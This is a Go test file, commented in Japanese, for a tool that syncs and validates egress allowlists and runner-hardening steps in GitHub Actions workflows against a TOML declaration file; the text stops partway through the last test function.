package main

import (
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"

	"terraform-aws-boilerplate/scripts/lib/checksdecl"
	"terraform-aws-boilerplate/scripts/lib/cientry"
	"terraform-aws-boilerplate/scripts/lib/egressdecl"
	"terraform-aws-boilerplate/scripts/lib/harden"
	"terraform-aws-boilerplate/scripts/lib/workflow"
	"terraform-aws-boilerplate/scripts/lib/xerrors"

	"terraform-aws-boilerplate/scripts/lib/testenv"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// editorconfig-checker-disable -- raw string の fixture は埋め込んだ TOML の字下げを持つ。撤回: fixture を外部ファイルへ移したとき

const testSSOT = `# comment
[class.base]
hosts = ["b1.test", "b2.test"]
ips = ["127.0.0.100"]

[class.mise]
hosts = [
  "m1.test",
  "m2.test",
]

[class.image]
includes = ["mise"]
hosts = ["i1.test"]

[job."a.yaml:one"]
classes = ["image"]
extra = ["x1.test"]

[job."b.yaml:two"]
classes = []

[job."b.yaml:audited"]
egress_policy = "audit"

[root."env/t/identity"]
jobs = ["a.yaml:one"]

[type.aws_x_]
hosts = ["i1.test"]

[type.aws_none]
hosts = []
`

// editorconfig-checker-enable

const workflowHead = "name: T\n\njobs:\n"

var (
	errWD = xerrors.New("getwd failed")
	// oneHosts は testSSOT が a.yaml:one へ展開する許可リスト。
	oneHosts = []string{"b1.test", "b2.test", "m1.test", "m2.test", "i1.test", "x1.test"}
	testIPs  = []string{"127.0.0.100"}
)

// testTerraform は testSSOT の root "env/t/identity" に置く設定。型は testSSOT の 2 つの type に 1 つずつ当たる。
const testTerraform = "resource \"aws_x_thing\" \"a\" {}\ndata \"aws_none\" \"b\" {}\n"

// testCIMake は testSSOT の root を実行する CI の入口。testWorkflow の one のジョブが呼ぶ。
var testCIMake = ciMakeFixture([3]string{cientry.Plan, "t", "identity"})

// legacyRecovery は、生成した name: を持つが run: が今の生成と違う回復の step。
var legacyRecovery = []string{
	"      - name: Prepare to retry hardening the runner",
	"        if: steps.harden-runner.outcome != 'success'",
	"        continue-on-error: true",
	"        timeout-minutes: 2",
	"        run: sleep 30 && sudo apt-get update",
}

// ciMakeFixture は cientry.Parse が読める ci.mk の本文を組む。entries は {種別, env, root}。
// 登録簿に無い種別の role は plan にする。
func ciMakeFixture(entries ...[3]string) string {
	var b strings.Builder
	var defined []string
	for _, e := range entries {
		if !slices.Contains(defined, e[0]) {
			defined = append(defined, e[0])
			b.WriteString("define CI_" + strings.ToUpper(e[0]) + "\nx\nendef\n")
		}
	}
	for _, e := range entries {
		target := "ci-" + e[0] + "-" + e[1] + "-" + e[2]
		role := "plan"
		if k, ok := cientry.Lookup(e[0]); ok {
			role = k.Role(cientry.Root(e[2]))
		}
		b.WriteString(".PHONY: " + target + "\n" +
			target + ": SHELL := /bin/bash\n" +
			target + ": TF_LOCAL_PROFILE := $(call CI_PROFILE," + e[1] + "," + role + ")\n" +
			target + ":\n\t@$(call CI_" + strings.ToUpper(e[0]) + "," + e[1] + "," + e[2] + ")\n")
	}
	return b.String()
}

// testWorkflow は、再試行の無い bullfrog の step（name と uses:）に tail を続け、その後ろへ checkout の step を置いた
// 1 ジョブの workflow。one のジョブは、さらに testSSOT の root を CI の入口で実行する。
func testWorkflow(jobID string, tail ...string) string {
	return jobWorkflow(jobID, append([]string{nameLine, usesLine}, tail...))
}

// jobWorkflow は、block を先頭の step の行として置き、その後ろへ checkout の step を置いた 1 ジョブの workflow。
func jobWorkflow(jobID string, block []string) string {
	var b strings.Builder
	b.WriteString(workflowHead + "  " + jobID + ":\n    steps:\n")
	for _, l := range block {
		b.WriteString(l + "\n")
	}
	b.WriteString("\n      - name: Checkout\n")
	if jobID == "one" {
		b.WriteString("\n      - name: Plan\n        run: make ci-plan-t-identity\n")
	}
	return b.String()
}

func staleWorkflow(jobID string) string {
	return testWorkflow(jobID, "        with:", "          egress-policy: block",
		"          allowed-endpoints: >", "            stale:443")
}

func syncedWorkflow(jobID, policy string, hosts ...string) string {
	return jobWorkflow(jobID, harden.Render(usesLine, renderWith(policy, testIPs, hosts)))
}

func syncedOne() string {
	return syncedWorkflow("one", policyBlock, oneHosts...)
}

// bWorkflow は testSSOT が宣言する b.yaml 側の 2 ジョブ（block と audit）を SSOT どおりに持つ workflow。
func bWorkflow() string {
	return syncedWorkflow("two", policyBlock, "b1.test", "b2.test") +
		strings.TrimPrefix(syncedWorkflow("audited", policyAudit), workflowHead)
}

func newTestRepo(t *testing.T, workflows map[string]string) string {
	t.Helper()
	root := t.TempDir()
	require.NoError(t, os.MkdirAll(filepath.Join(root, ".github", "workflows"), 0o750))
	require.NoError(t, os.WriteFile(filepath.Join(root, ssotFile), []byte(testSSOT), filePerm))
	writeFile(t, root, "env/t/identity/main.tf", testTerraform)
	writeFile(t, root, "usecases/u/reference/main.tf", testTerraform)
	writeFile(t, root, cientry.Makefile, testCIMake)
	writeFile(t, root, checksdecl.File, checksJSON("[]"))
	for name, body := range workflows {
		require.NoError(t, os.WriteFile(filepath.Join(root, ".github", "workflows", name), []byte(body), filePerm))
	}
	return root
}

// checksJSON は、検査 checkName の paths を paths（JSON の配列）とし、newTestRepo の a.yaml を workflow とする宣言。
func checksJSON(paths string) string {
	return `{"checks": [{"name": "` + checkName + `", "workflow": "a.yaml", "paths": ` + paths + `, "scope": "tree", "required": true}]}`
}

// coveringPaths は、a.yaml の実行の入力（gate の定義と workflow）と、testSSOT の pathsInputs をすべて覆う paths。
const coveringPaths = `[".github/settings/checks.json", "Makefile", ".makefiles/**", ".github/workflows/**", ".github/egress.toml",
	"env/**", "usecases/**", "modules/**", "scripts/egress/**", "scripts/lib/**", "scripts/go.mod", "scripts/go.sum"]`

// unlockTestRepo は newTestRepo に、b.yaml の two のジョブが run で CI の入口を呼び、testSSOT の root がそのジョブも
// 名指す宣言を足したリポジトリ。two の許可リストは base だけで、型の宛先 i1.test を持たない。
func unlockTestRepo(t *testing.T, run string) string {
	t.Helper()
	b := syncedWorkflow("two", policyBlock, "b1.test", "b2.test") + "\n      - name: Unlock\n        run: " + run + "\n" +
		strings.TrimPrefix(syncedWorkflow("audited", policyAudit), workflowHead)
	root := newTestRepo(t, map[string]string{"a.yaml": syncedWorkflow("one", policyBlock, oneHosts...), "b.yaml": b})
	writeFile(t, root, cientry.Makefile, ciMakeFixture(
		[3]string{cientry.Plan, "t", "identity"}, [3]string{cientry.Apply, "t", "identity"}, [3]string{cientry.Unlock, "t", "identity"}))
	ssot := strings.Replace(testSSOT, `jobs = ["a.yaml:one"]`, `jobs = ["a.yaml:one", "b.yaml:two"]`, 1)
	require.NotEqual(t, testSSOT, ssot)
	writeFile(t, root, ssotFile, ssot)
	return root
}

func writeFile(t *testing.T, root, rel, body string) {
	t.Helper()
	p := filepath.Join(root, filepath.FromSlash(rel))
	require.NoError(t, os.MkdirAll(filepath.Dir(p), 0o750))
	require.NoError(t, os.WriteFile(p, []byte(body), filePerm))
}

func mustParse(t *testing.T, body string) *ssot {
	t.Helper()
	d, err := egressdecl.Parse(body)
	require.NoError(t, err)
	return &ssot{Decl: d}
}

func Test_run(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("apply はブロックを SSOT の内容へ書き換える", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
			})
			require.NoError(t, run([]string{"apply"}, func() (string, error) { return root, nil }))
			got, err := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, syncedWorkflow("one", policyBlock, oneHosts...), string(got))
		})

		t.Run(".yml の workflow も走査対象にする", func(t *testing.T) {
			t.Parallel()
			// GitHub は .yaml と .yml をどちらも workflow として実行する。片方だけを
			// 走査していると、SSOT が知らない job が黙って通る。SSOT は c.yml を
			// 知らないので、走査していれば errJobMissing で落ちる。
			root := newTestRepo(t, map[string]string{
				"a.yaml": syncedWorkflow("one", policyBlock, oneHosts...),
				"b.yaml": bWorkflow(),
				"c.yml":  syncedWorkflow("three", policyBlock, "b1.test", "b2.test"),
			})
			require.ErrorIs(t, run([]string{"check"}, func() (string, error) { return root, nil }), errJobMissing)
		})

		t.Run("check はドリフトが無ければ成功する", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": syncedWorkflow("one", policyBlock, oneHosts...),
				"b.yaml": bWorkflow(),
			})
			assert.NoError(t, run([]string{"check"}, func() (string, error) { return root, nil }))
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("サブコマンドが無ければ usage を返す", func(t *testing.T) {
			t.Parallel()
			err := run(nil, func() (string, error) { return "", nil })
			require.ErrorIs(t, err, errUsage)
		})

		t.Run("未知のサブコマンドは usage を返す", func(t *testing.T) {
			t.Parallel()
			err := run([]string{"resolve"}, func() (string, error) { return "", nil })
			require.ErrorIs(t, err, errUsage)
		})

		t.Run("check はドリフトを報告し、ファイルを書き換えない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
			})
			require.ErrorIs(t, run([]string{"check"}, func() (string, error) { return root, nil }), errEgressDrift)
			got, err := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})

		t.Run("bullfrog の step が 1 件も無ければ弾く", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": workflowHead + "  one:\n    uses: ./.github/workflows/notify.yaml\n",
			})
			require.ErrorIs(t, run([]string{"check"}, func() (string, error) { return root, nil }), errNoTargets)
		})

		t.Run("apply は 1 ファイルでも失敗すれば何も書かない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
				"c.yaml": staleWorkflow("unknown"),
			})
			require.ErrorIs(t, run([]string{"apply"}, func() (string, error) { return root, nil }), errJobMissing)
			got, err := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})

		t.Run("型が呼ぶ宛先がジョブに無ければ、apply は何も書かない", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": staleWorkflow("one"),
				"b.yaml": bWorkflow(),
			})
			writeFile(t, root, "env/t/identity/kms.tf", "resource \"aws_x_key\" \"k\" {}\nresource \"aws_y_key\" \"k\" {}\n")
			require.ErrorIs(t, run([]string{"apply"}, func() (string, error) { return root, nil }), egressdecl.ErrTypeUnmapped)
			got, err := os.ReadFile(filepath.Join(root, ".github", "workflows", "a.yaml")) //nolint:gosec // path from t.TempDir
			require.NoError(t, err)
			assert.Equal(t, staleWorkflow("one"), string(got))
		})

		t.Run("check はドリフトが無くても paths の覆いが欠ければ弾く", func(t *testing.T) {
			t.Parallel()
			root := newTestRepo(t, map[string]string{
				"a.yaml": syncedWorkflow("one", policyBlock, oneHosts...),
				"b.yaml": bWorkflow(),
			})
			writeFile(t, root, checksdecl.File, checksJSON(`[".github/**"]`))
			require.ErrorIs(t, run([]string{"check"}, func() (string, error) { return root, nil }), checksdecl.ErrCoverage)
		})

		t.Run("作業ディレクトリの取得失敗を伝播する", func(t *testing.T) {
			t.Parallel()
			err := run([]string{"check"}, func() (string, error) { return "", errWD })
			require.ErrorIs(t, err, errWD)
		})
	})
}

func Test_unclaimedLine(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("すべての行が割り当てられていれば無しを返す", func(t *testing.T) {
			t.Parallel()
			body := "# head\n" + staleWorkflow("one")
			_, ok := unclaimedLine(body, workflow.SplitJobs(body))
			assert.False(t, ok)
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("最初の見出しより前の本文を返す", func(t *testing.T) {
			t.Parallel()
			body := workflowHead + "  bad.job:\n    steps:\n" + strings.TrimPrefix(staleWorkflow("one"), workflowHead)
			l, ok := unclaimedLine(body, workflow.SplitJobs(body))
			require.True(t, ok)
			assert.Equal(t, workflow.Line{Number: 4, Text: "  bad.job:"}, l)
		})
	})
}

func Test_scanJobs(t *testing.T) {
	t.Parallel()

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()

		t.Run("再試行の無いジョブは本体の step の範囲を返す", func(t *testing.T) {
			t.Parallel()
			targets, err := scanJobs("a.yaml", staleWorkflow("one"))
			require.NoError(t, err)
			// 0 起点で name: は 5 行目、uses: は 6 行目、with: の4行は 7-10 行目。
			assert.Equal(t, []target{{jobKey: "a.yaml:one", start: 5, end: 11, uses: usesLine, mentions: 1}}, targets)
		})

		t.Run("生成した対は本体の頭から再試行の末尾までを範囲にする", func(t *testing.T) {
			t.Parallel()
			targets, err := scanJobs("a.yaml", syncedOne())
			require.NoError(t, err)
			pair := harden.Render(usesLine, renderWith(policyBlock, testIPs, oneHosts))
			assert.Equal(t, []target{{jobKey: "a.yaml:one", start: 5, end: 5 + len(pair), uses: usesLine, mentions: 2}}, targets)
		})

		// `*` の直後が英数字でないワイルドカードと、run: の && はエイリアスやアンカーではない。
		t.Run("ワイルドカードと && をアンカーとして扱わない", func(t *testing.T) {
			t.Parallel()
			body := strings.Replace(syncedOne(), "      - name: Checkout\n", "      - name: Checkout\n        run: a && b '*.yaml'\n", 1)
			require.NotEqual(t, syncedOne(), body)
			_, err := scanJobs("a.yaml", body)
			assert.NoError(t, err)
		})

		t.Run("三つ組の後ろで Guard で始まる always() の step を通す", func(t *testing.T) {
			t.Parallel()
			body := strings.Replace(syncedOne(), "      - name: Checkout\n", "      - name: Checkout\n        if: "+harden.Guard+" && always()\n", 1)
			_, err := scanJobs("a.yaml", body)
			assert.NoError(t, err)
		})

		t.Run("複数ジョブを job id で識別する", func(t *testing.T) {
			t.Parallel()
			targets, err := scanJobs("b.yaml", bWorkflow())
			require.NoError(t, err)
			require.Len(t, targets, 2)
			assert.Equal(t, "b.yaml:two", targets[0].jobKey)
			assert.Equal(t, "b.yaml:audited", targets[1].jobKey)
		})

		t.Run("引用符付きの job id を読む", func(t *testing.T) {
			t.Parallel()
			body := strings.Replace(staleWorkflow("one"), "  one:", `  "one":`, 1)
			targets, err := scanJobs("a.yaml", body)
			require.NoError(t, err)
			require.Len(t, targets, 1)
			assert.Equal(t, "a.yaml:one", targets[0].jobKey)
		})

		t.Run("steps を持たないジョブは対象外にする", func(t *testing.T) {
			t.Parallel()
			body := staleWorkflow("one") + "\n  notify-failure:\n    uses: ./.github/workflows/notify.yaml\n"
			targets, err := scanJobs("a.yaml", body)
			require.NoError(t, err)
			assert.Len(t, targets, 1)
		})

		t.Run("コメント行の bullfrog は数えない", func(t *testing.T) {
			t.Parallel()
			body := "# bullfrogsec/bullfrog の説明\n" + staleWorkflow("one")
			_, err := scanJobs("a.yaml", body)
			assert.NoError(t, err)
		})

		// 取り込まれれば bullfrog の step に未知のキーが載り、形の検査が落ちる。
		t.Run("steps の後ろのジョブレベルのキーは step に含めない", func(t *testing.T) {
			t.Parallel()
			body := testWorkflow("one", "        with:", "          egress-policy: block")
			body = strings.TrimSuffix(body, "\n      - name: Checkout\n") + "    timeout-minutes: 5\n"
			targets, err := scanJobs("a.yaml", body)
			require.NoError(t, err)
			assert.Equal(t, []target{{jobKey: "a.yaml:one", start: 5, end: 9, uses: usesLine, mentions: 1}}, targets)
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()

		t.Run("steps があるのに bullfrog が無いジョブを弾く", func(t *testing.T) {
			t.Parallel()
			body := workflowHead + "  one:\n    steps:\n      - name: Checkout\n        uses: actions/checkout@x\n"
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepMissing)
		})

		t.Run("bullfrog が最初の step でなければ弾く", func(t *testing.T) {
			t.Parallel()
			body := workflowHead + "  one:\n    steps:\n      - name: Checkout\n        uses: actions/checkout@x\n" +
				"      - name: Harden the runner\n        uses: bullfrogsec/bullfrog@x\n"
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepNotFirst)
		})

		// 本体と再試行の間に別の step があると、その step は hardening の前に走る。
		t.Run("2つ目の bullfrog が本体の直後にも3番目にも無ければ弾く", func(t *testing.T) {
			t.Parallel()
			body := staleWorkflow("one") + "      - name: Again\n        uses: bullfrogsec/bullfrog@x\n"
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepNotFirst)
		})

		// 間の step は書き直す範囲に入るので、生成した回復の step の name: を持たなければ apply が黙って消す。
		recovery := strings.Join(harden.Recovery(), "\n") + "\n"
		for name, other := range map[string]string{
			"別の run: の step":   "      - name: Other\n        run: make x\n",
			"名前を変えた回復の step":   strings.Replace(recovery, "Prepare to retry hardening the runner", "Prepare", 1),
			"後ろに空行のある回復の step": recovery + "\n",
		} {
			t.Run("本体と再試行の間が"+name+"なら弾く", func(t *testing.T) {
				t.Parallel()
				body := strings.Replace(syncedOne(), recovery, other, 1)
				require.NotEqual(t, syncedOne(), body)
				_, err := scanJobs("a.yaml", body)
				require.ErrorIs(t, err, errStepMalformed)
			})
		}
		for name, other := range map[string]string{
			"旧い字面の回復の step":               strings.Join(legacyRecovery, "\n") + "\n",
			"timeout-minutes の無い回復の step": strings.Replace(recovery, "        timeout-minutes: 2\n", "", 1),
		} {
			t.Run("本体と再試行の間が生成した name: を持つ"+name+"なら、書き直す範囲として受ける", func(t *testing.T) {
				t.Parallel()
				body := strings.Replace(syncedOne(), recovery, other, 1)
				require.NotEqual(t, syncedOne(), body)
				targets, err := scanJobs("a.yaml", body)
				require.NoError(t, err)
				require.Len(t, targets, 1)
			})
		}

		t.Run("1 ジョブに 3 つの bullfrog を弾く", func(t *testing.T) {
			t.Parallel()
			body := strings.Replace(syncedOne(), "      - name: Checkout\n", "      - name: Again\n        uses: bullfrogsec/bullfrog@x\n      - name: Checkout\n", 1)
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepDuplicate)
		})

		// 本体の後ろの行は書き直す範囲に入るので、apply が黙って消す。
		for name, between := range map[string]string{
			"コメント": "      # 再試行の説明\n",
			"空行":   "\n",
		} {
			t.Run("本体と再試行の間の"+name+"を弾く", func(t *testing.T) {
				t.Parallel()
				body := strings.Replace(syncedOne(), "      - name: Harden the runner (retry)\n", between+"      - name: Harden the runner (retry)\n", 1)
				_, err := scanJobs("a.yaml", body)
				require.ErrorIs(t, err, errStepMalformed)
			})
		}

		// status の関数は暗黙の success() を外すので、bullfrog が2つとも落ちた job で制限の無いまま走る。
		t.Run("三つ組の後ろで Guard の無い always() の step を弾く", func(t *testing.T) {
			t.Parallel()
			body := strings.Replace(syncedOne(), "      - name: Checkout\n", "      - name: Checkout\n        if: always()\n", 1)
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepGuard)
		})

		// 三つ組へ書き直す前の形でも、その後ろの step は同じ検査を受ける。
		oldPair := func() []string {
			with := renderWith(policyBlock, testIPs, oneHosts)
			var pair []string
			pair = append(pair, harden.Head()...)
			pair = append(pair, usesLine)
			pair = append(pair, with...)
			pair = append(pair, "      - name: Harden the runner (retry)", "        if: "+harden.RetryIf, usesLine)
			return append(pair, with...)
		}
		for name, body := range map[string]string{
			"再試行の無い本体": testWorkflow("one", renderWith(policyBlock, testIPs, oneHosts)...),
			"回復の無い古い対": jobWorkflow("one", oldPair()),
		} {
			t.Run(name+"の後ろで Guard の無い always() の step を弾く", func(t *testing.T) {
				t.Parallel()
				broken := strings.Replace(body, "      - name: Checkout\n", "      - name: Checkout\n        if: always()\n", 1)
				require.NotEqual(t, body, broken)
				_, err := scanJobs("a.yaml", broken)
				require.ErrorIs(t, err, errStepGuard)
			})
		}

		// 書き直す範囲は本体だけなので、残った回復の step と生成した回復の step が2つ並ぶ。
		t.Run("再試行の無い本体のすぐ後ろの回復の step を弾く", func(t *testing.T) {
			t.Parallel()
			block := append(append(append(harden.Head(), usesLine), renderWith(policyBlock, testIPs, oneHosts)...), harden.Recovery()...)
			_, err := scanJobs("a.yaml", jobWorkflow("one", block))
			require.ErrorIs(t, err, errStepMalformed)
		})

		// エイリアスの値は別の行から持ち込まれるので、if: の行を読む検査はその値を見ない。
		for name, c := range map[string]struct{ from, to string }{
			"job の env: のアンカーと step の if: のエイリアス": {"    steps:\n", "    env:\n      X: &g ${{ always() }}\n    steps:\n"},
			"マージキー": {"      - name: Checkout\n", "      - name: Checkout\n        <<: *m\n"},
		} {
			t.Run(name+"を弾く", func(t *testing.T) {
				t.Parallel()
				body := strings.Replace(syncedOne(), c.from, c.to, 1)
				require.NotEqual(t, syncedOne(), body)
				_, err := scanJobs("a.yaml", body)
				require.ErrorIs(t, err, errYAMLAlias)
			})
		}

		t.Run("step の外で bullfrog を名指しすると弾く", func(t *testing.T) {
			t.Parallel()
			body := staleWorkflow("one") + "  two:\n    uses: bullfrogsec/bullfrog/.github/workflows/x.yaml@x\n"
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepMalformed)
		})

		t.Run("jobs: を持たない workflow を弾く", func(t *testing.T) {
			t.Parallel()
			_, err := scanJobs("a.yaml", "name: T\non: push\n")
			require.ErrorIs(t, err, errWorkflowNoJobs)
		})

		// 切り出しが job を 1 つも読めなければ、bullfrog の無い job も 0 件として緑になる。
		t.Run("jobs: の下に読める job が無い workflow を弾く", func(t *testing.T) {
			t.Parallel()
			_, err := scanJobs("a.yaml", workflowHead+"    one:\n        steps:\n            - run: x\n")
			require.ErrorIs(t, err, errWorkflowNoJobs)
		})

		// 切り出しが step を読めない job は、bullfrog の有無を判定できないまま通ってしまう。
		for name, body := range map[string]string{
			"字下げの無い sequence":  "    steps:\n    - run: x\n",
			"flow style":       "    steps: [{run: x}]\n",
			"引用符付きの steps":     "    \"steps\":\n      - run: x\n",
			"steps も uses も無い": "    runs-on: ubuntu-24.04\n",
		} {
			t.Run(name+"のジョブを弾く", func(t *testing.T) {
				t.Parallel()
				_, err := scanJobs("a.yaml", workflowHead+"  one:\n"+body)
				require.ErrorIs(t, err, errJobUnparsed)
			})
		}

		// 読めない見出しの job は直前の job の本文に吸収され、bullfrog の有無を誰も見なくなる。
		t.Run("読めない見出しの job を弾く", func(t *testing.T) {
			t.Parallel()
			body := staleWorkflow("one") + "  two job:\n    steps:\n      - run: x\n"
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errJobUnparsed)
		})

		t.Run("最初の job の見出しが読めなければ弾く", func(t *testing.T) {
			t.Parallel()
			body := workflowHead + "  bad.job:\n    steps:\n      - run: x\n" + strings.TrimPrefix(staleWorkflow("one"), workflowHead)
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errJobUnparsed)
		})

		t.Run("タブで字下げした job を弾く", func(t *testing.T) {
			t.Parallel()
			body := staleWorkflow("one") + "\ttwo:\n\t\tsteps:\n"
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errJobUnparsed)
		})

		t.Run("CRLF の workflow を弾く", func(t *testing.T) {
			t.Parallel()
			_, err := scanJobs("a.yaml", strings.ReplaceAll(staleWorkflow("one"), "\n", "\r\n"))
			require.Error(t, err)
		})

		t.Run("jobs: の外で bullfrog を名指しすると弾く", func(t *testing.T) {
			t.Parallel()
			body := "env:\n  X: bullfrogsec/bullfrog\n" + staleWorkflow("one")
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepMalformed)
		})

		t.Run("steps を持つジョブのジョブレベルで bullfrog を名指しすると弾く", func(t *testing.T) {
			t.Parallel()
			body := strings.Replace(staleWorkflow("one"), "    steps:\n", "    env:\n      X: bullfrogsec/bullfrog\n    steps:\n", 1)
			_, err := scanJobs("a.yaml", body)
			require.ErrorIs(t, err, errStepMalformed)
		})

		t.Run("空の steps のジョブを弾く", func(t *testing.T) {
			t.Parallel()
			_, err := scanJobs("a.yaml", workflowHead+"  one:\n    steps: []\n")
			require.ErrorIs(t, err, errJobUnparsed)
		})

		t.Run("形の崩れた step を伝播する", func(t *testing.T) {
			t.Parallel()
			_, err := scanJobs("a.yaml", testWorkflow("one", "        if: always()"))
			require.ErrorIs(t, err, errStepMalformed)
		})
	})
}

func Test_checkGuards(t *testing.T) {
	t.Parallel()

	guarded := harden.Guard + " && "
	stepsOf := func(t *testing.T, ifs ...string) []workflow.Step {
		t.Helper()
		var b strings.Builder
		b.WriteString(workflowHead + "  one:\n    steps:\n")
		for i, c := range ifs {
			b.WriteString("      - name: S" + strconv.Itoa(i) + "\n        if: " + c + "\n        run: make x\n")
		}
		split := workflow.SplitJobs(b.String())
		require.Len(t, split.Jobs, 1)
		return workflow.SplitSteps(split.Jobs[0])
	}
	rawSteps := func(t *testing.T, body string) []workflow.Step {
		t.Helper()
		split := workflow.SplitJobs(workflowHead + "  one:\n    steps:\n" + body)
		require.Len(t, split.Jobs, 1)
		return workflow.SplitSteps(split.Jobs[0])
	}

	t.Run("正常系", func(t *testing.T) {
		t.Parallel()
		for name, cond := range map[string]string{
			"status の関数を持たない if:":                 "github.event_name == 'pull_request'",
			"Guard で始まる always()":                 guarded + "always()",
			"Guard で始まり残りが括弧の中の ||":               guarded + "always() && (a == 'x' || b == 'y')",
			"${{ }} で囲んだ Guard で始まる !cancelled()": "${{ " + guarded + "!cancelled() }}",
			"Guard で始まる failure()":                guarded + "failure()",
			"Guard の後ろの文字列の中の ||":                 guarded + "always() && x == 'a||b'",
		} {
			t.Run(name+"を通す", func(t *testing.T) {
				t.Parallel()
				assert.NoError(t, checkGuards(stepsOf(t, cond)))
			})
		}
		for name, body := range map[string]string{
			"block scalar で Guard から始まる always()": "      - name: S\n        if: >-\n          " + guarded + "\n          always()\n        run: make x\n",
			"字下げの指示子を持つ block scalar の Guard 付き式": "      - name: S\n        if: |2\n          " + guarded + "always()\n        run: make x\n",
			"コメントの行の always()":                    "      - name: S\n        # always() は書かない\n        run: make x\n",
		} {
			t.Run(name+"を通す", func(t *testing.T) {
				t.Parallel()
				assert.NoError(t, checkGuards(rawSteps(t, body)))
			})
		}
		t.Run("if: の無い step を通す", func(t *testing.T) {
			t.Parallel()
			assert.NoError(t, checkGuards(rawSteps(t, "      - name: S\n        run: make x\n")))
		})
		t.Run("step が0件なら通す", func(t *testing.T) {
			t.Parallel()
			assert.NoError(t, checkGuards(nil))
		})
	})

	t.Run("異常系", func(t *testing.T) {
		t.Parallel()
		for name, cond := range map[string]string{
			"Guard の無い always()":            "always()",
			"Guard の無い failure()":           "failure()",
			"Guard の無い !cancelled()":        "!cancelled()",
			"Guard の無い大文字の Always()":        "Always()",
			"Guard の無い大文字の CANCELLED()":     "!CANCELLED()",
			"括弧の前に空白を置いた always ()":         "always ()",
			"Guard が後ろにある always()":         "always() && " + harden.Guard,
			"Guard の後の括弧の外の ||":             guarded + "always() || a == 'x'",
			"Guard を || でつないだ always()":     harden.Guard + " || always()",
			"Guard の id が違う always()":       strings.Replace(guarded, harden.RetryID, "retry", 1) + "always()",
			"${{ }} の中で Guard の無い always()": "${{ always() && github.event_name == 'pull_request' }}",
			"文字列の中の閉じ括弧の後の ||":              guarded + "always() && contains(x, ')') || true",
			"文字列の中の開き括弧の後の ||":              guarded + "always() && x == '(' || true",
			"開いていない閉じ括弧の後の ||":              guarded + "always()) || (true",
			"閉じていない文字列":                     guarded + "always() && x == 'a",
			"閉じていない ${{":                    "${{ " + guarded + "always()",
			"引用符で囲んだ Guard 付きの式":            "'" + guarded + "always()'",
		} {
			t.Run(name+"を弾く", func(t *testing.T) {
				t.Parallel()
				require.ErrorIs(t, checkGuards(stepsOf(t, cond)), errStepGuard)
			})
		}
		// 読めない書き方の status の関数は、if: の式の外の行として数え直しで落ちる。
		for name, body := range map[string]string{
			"先頭のキーを if: にした step":             "      - if: always()\n        run: make x\n",
			"引用符で囲んだ if のキー":                  "      - name: S\n        \"if\": always()\n        run: make x\n",
			"フロースタイルの step":                   "      - {name: S, if: always(), run: make x}\n",
			"run: の中の always()":               "      - name: S\n        run: echo 'always()'\n",
			"Guard の次の行で || を継ぐ plain scalar": "      - name: S\n        if: " + guarded + "always()\n          || true\n        run: make x\n",
			"次の行に always() を継ぐ plain scalar":  "      - name: S\n        if: github.event_name == 'push'\n          && always()\n        run: make x\n",
			"次の行へ続く ${{":                      "      - name: S\n        if: ${{ github.event_name == 'push' &&\n          always() }}\n        run: make x\n",
			"引用符のキーで関数名と括弧を別の行に割った式":          "      - name: S\n        \"if\": always\n          ()\n        run: make x\n",
			"フロースタイルで関数名と括弧を別の行に割った式":         "      - {name: S, if: always\n          (), run: make x}\n",
			"9桁の字下げの block scalar":            "      - name: S\n        if: |\n         always()\n        run: make x\n",
			"空行の後ろに || を継ぐ block scalar":      "      - name: S\n        if: >-\n          " + guarded + "always()\n\n          || true\n        run: make x\n",
		} {
			t.Run(name+"を弾く", func(t *testing.T) {
				t.Parallel()
				require.ErrorIs(t, checkGuards(rawSteps(t, body)), errStepGuard)
			})
		}
		t.Run("2つ目の step だけが Guard を欠いても弾く", func(t *testing.T) {
			t.Parallel()
			require.ErrorIs(t, checkGuards(stepsOf(t, guarded+"always()", "always()")), errStepGuard)
		})
	})
}

func Test_stepIf(t *testing.T) {
	t.Parallel()

	stepOf := func(lines ...string) workflow.Step {
		st := workflow.Step{}
		for i, l := range lines {
			st.Lines = append(st.Lines, workflow.Line{Number: i + 1, Text: l})
		}
		return st
	}
	t.Run("1行の if: の式と、その行だけを返す", func(t *testing.T) {
